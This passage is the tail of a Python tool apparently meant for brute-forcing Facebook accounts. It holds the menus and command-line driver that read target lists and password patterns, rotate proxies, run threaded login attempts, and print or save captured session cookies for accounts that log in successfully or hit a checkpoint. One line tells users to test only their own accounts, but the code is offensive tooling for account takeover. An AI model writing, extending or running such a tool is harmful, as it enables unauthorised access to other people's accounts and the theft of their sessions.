    print("%s The process has completed" % WHITE)
    print("%s Total OK/CP : %s%d/%d%s" % (WHITE, GREEN, runner.ok, runner.cp, N))
    if show_cookie:
        for hit_ in runner.hits:
            print("%s[%s%s%s] %s|%s%s" % (GREEN, WHITE,
                                          "CP" if hit_["status"] == "CHECKPOINT" else "OK",
                                          GREEN, hit_["uid"], hit_["password"], N))
            print("%s    %s%s" % (WHITE, hit_["cookie_header"], N))
    print("%s ACCEPTED : %s" % (WHITE, cfile))
    print("%s 2FA/CP   : %s" % (WHITE, cpfile))
    linex()
    ask("%s Press enter to back " % WHITE)
    back()


def check_connection():
    linex()
    pool = None
    raw = ask("%s<%s~~%s>%s PROXY (Enter = direct) : %s" %
              (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip()
    if raw:
        pool = ProxyPool([raw])
    proxy = pool.acquire() if pool else None
    try:
        sess, desc, ctx = establish_session(DEFAULT_ENGINE, proxy, "en-US,en;q=0.9")
    except Exception as e:
        linex()
        animation(" %s[×]%s CHECK FAILED : %s" % (RED, WHITE, e))
        time.sleep(2)
        return back()
    datr = cookies_snapshot(sess).get("datr")
    linex()
    print("%s[%s✓%s]%s ENGINE : %s" % (WHITE, GREEN, WHITE, WHITE, desc))
    print("%s[%s✓%s]%s DATR   : %s" % (WHITE, GREEN, WHITE, WHITE, datr))
    print("%s[%s✓%s]%s LSD    : %s" % (WHITE, GREEN, WHITE, WHITE, ctx.get("lsd")))
    print("%s[%s✓%s]%s KEY    : id=%s curve25519=%s..." %
          (WHITE, GREEN, WHITE, WHITE, ctx.get("key_id"), (ctx.get("pub_key") or "")[:24]))
    linex()
    ask("%s Press enter to back " % WHITE)
    back()


def login_menu():
    global _uname
    clear_screen()

    missing = missing_modules()
    if missing:
        banner_logo()
        print("%s[!] missing modules: %s%s" % (RED, ", ".join(missing), N))
        print("%s    install them with:%s" % (YELLOW, N))
        for cmd in setup_lines():
            print("      %s%s" % (WHITE, cmd))
        print()
        ask("%s Press enter to continue anyway " % WHITE)

    _uname = ask("%s WHAT IS YOUR NAME %s: %s" % (BLUE, GREEN, WHITE)).strip() or "FRIEND"
    main_menu()


def main():
    global _uname
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

    if "--check" in sys.argv:
        pool = None
        try:
            sess, desc, ctx = establish_session(DEFAULT_ENGINE, None, "en-US,en;q=0.9")
        except Exception as e:
            raise SystemExit("[-] check failed: %s" % e)
        log("[+] engine %s | datr=%s | lsd=%s" %
            (desc, cookies_snapshot(sess).get("datr"), ctx.get("lsd")))
        log("[+] password encryption key: id=%s curve25519=%s..." %
            (ctx.get("key_id"), (ctx.get("pub_key") or "")[:24]))
        log("[+] Facebook login reachable - everything looks good (no login attempted).")
        return

    if "--targets" in sys.argv:
        # quick non-interactive run:  --targets file [patterns...] [--literal]
        #                              [--proxy=URL] [--proxy-file=FILE]
        path = sys.argv[sys.argv.index("--targets") + 1]
        literal = "--literal" in sys.argv
        patterns = [a for a in sys.argv[sys.argv.index("--targets") + 2:]
                    if not a.startswith("--")]
        proxies = []
        for a in sys.argv:
            if a.startswith("--proxy="):
                proxies.append(a.split("=", 1)[1])
            elif a.startswith("--proxy-file="):
                with open(a.split("=", 1)[1], "r", encoding="utf-8-sig") as f:
                    proxies.extend(ln.strip() for ln in f if ln.strip()
                                   and not ln.startswith("#"))
        pool = ProxyPool(proxies) if proxies else None
        targets, bad = parse_target_file(path, literal=literal)
        if bad:
            log("[!] %d malformed lines skipped" % bad)
        if not targets:
            raise SystemExit("[x] no usable targets in %s" % path)
        if not literal and not patterns:
            raise SystemExit("[x] give at least one pattern, e.g.  "
                             "python fb_brute_pc.py --targets list.txt first123")
        log("[*] tip: only use this on accounts you own or are allowed to test.")
        cfg = Config(threads=12 if pool else 2, literal=literal)
        runner = execute_run(cfg, targets, patterns, pool,
                             cookie_path(), checkpoint_path(), status_cb=draw_status)
        print()
        print("  OK/CP: %d/%d   ->  %s" % (runner.ok, runner.cp, cookie_path()))
        return

    bootstrap()
    while True:
        try:
            login_menu()
        except KeyboardInterrupt:
            print("\n%s[!] stopped by user (Ctrl+C).%s" % (RED, N))
            sys.exit(0)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] stopped by user (Ctrl+C).")
